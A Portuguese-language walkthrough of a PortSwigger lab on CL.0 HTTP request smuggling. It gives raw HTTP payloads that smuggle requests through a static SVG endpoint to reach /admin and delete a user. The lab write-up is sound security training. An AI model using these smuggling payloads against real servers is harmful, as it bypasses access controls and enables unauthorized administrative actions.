# Lab 15 — CL.0 request smuggling

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/request-smuggling/browser/cl-0/lab-cl-0-request-smuggling  
**Categoria:** HTTP Request Smuggling

## Objetivo
Identificar um endpoint vulnerável a CL.0 (que ignora o Content-Length), usá-lo para smugglar uma requisição e acessar `/admin` para deletar `carlos`.

## Vulnerabilidade
**CL.0**: Certos endpoints — geralmente para arquivos estáticos (imagens, CSS, SVG) que não esperam corpo — **ignoram completamente o Content-Length**. O front-end usa o CL real; o back-end trata como CL=0. O corpo da requisição (que o back-end ignora) fica no socket como prefixo da próxima requisição na mesma conexão keep-alive.

## Configuração do Burp Suite
- No Repeater: crie dois tabs e **agrupe-os**
- Configuração de envio: **"Send group in sequence (single connection)"**
- Não use "Update Content-Length" automático — o CL no Tab 1 é calculado manualmente

## Passos para resolver

### Passo 1: Identificar endpoint vulnerável
1. No Repeater, crie dois tabs e agrupe-os
2. **Tab 1** (ataque): cole o payload de teste abaixo
3. **Tab 2** (normal): cole o GET simples abaixo
4. Selecione "Send group in sequence (single connection)"
5. Se Tab 2 retornar 404 → `/resources/images/blog.svg` é vulnerável a CL.0

### Passo 2: Acessar painel admin
1. Substitua `GET /hopefully404` por `GET /admin` no Tab 1
2. Reenvie o grupo em sequência
3. Tab 2 retorna o conteúdo do `/admin`

### Passo 3: Deletar carlos
1. Substitua por `GET /admin/delete?username=carlos` no Tab 1
2. Reenvie o grupo

## Payload HTTP Raw

### Tab 1 — Ataque (teste de vulnerabilidade):
```http
POST /resources/images/blog.svg HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 34

GET /hopefully404 HTTP/1.1
Foo: x
```

### Tab 2 — Normal:
```http
GET / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
```

### Tab 1 — Payload de exploração final (deletar carlos):
```http
POST /resources/images/blog.svg HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SUA-SESSAO
Connection: keep-alive
Content-Length: 52

GET /admin/delete?username=carlos HTTP/1.1
Foo: x
```

## Por que funciona
1. **Endpoint `/resources/images/blog.svg`:** é um arquivo estático. O servidor não processa corpo para imagens SVG — ignora o Content-Length completamente (CL=0 implícito)
2. **Na mesma conexão keep-alive:** o "corpo" da requisição POST (nosso `GET /hopefully404 HTTP/1.1\r\nFoo: x`) não é lido pelo servidor e fica no socket
3. **Tab 2:** o servidor lê o `GET /` mas encontra no socket o prefixo `GET /hopefully404 HTTP/1.1\r\nFoo: x` ainda pendente — processa `/hopefully404` → 404
4. A resposta 404 é entregue ao Tab 2 (que esperava GET /) → CL.0 confirmado

**Por que usar `Connection: keep-alive`:** é essencial para que os dois tabs compartilhem a mesma conexão TCP. Sem keep-alive, o servidor fecharia a conexão após o POST e o "prefixo" smugglado seria descartado.

**Cálculo do Content-Length no Tab 1:** deve ser exatamente o número de bytes da requisição smugglada (`GET /hopefully404 HTTP/1.1\r\nFoo: x` = 34 bytes; `GET /admin/delete?username=carlos HTTP/1.1\r\nFoo: x` = 52 bytes).
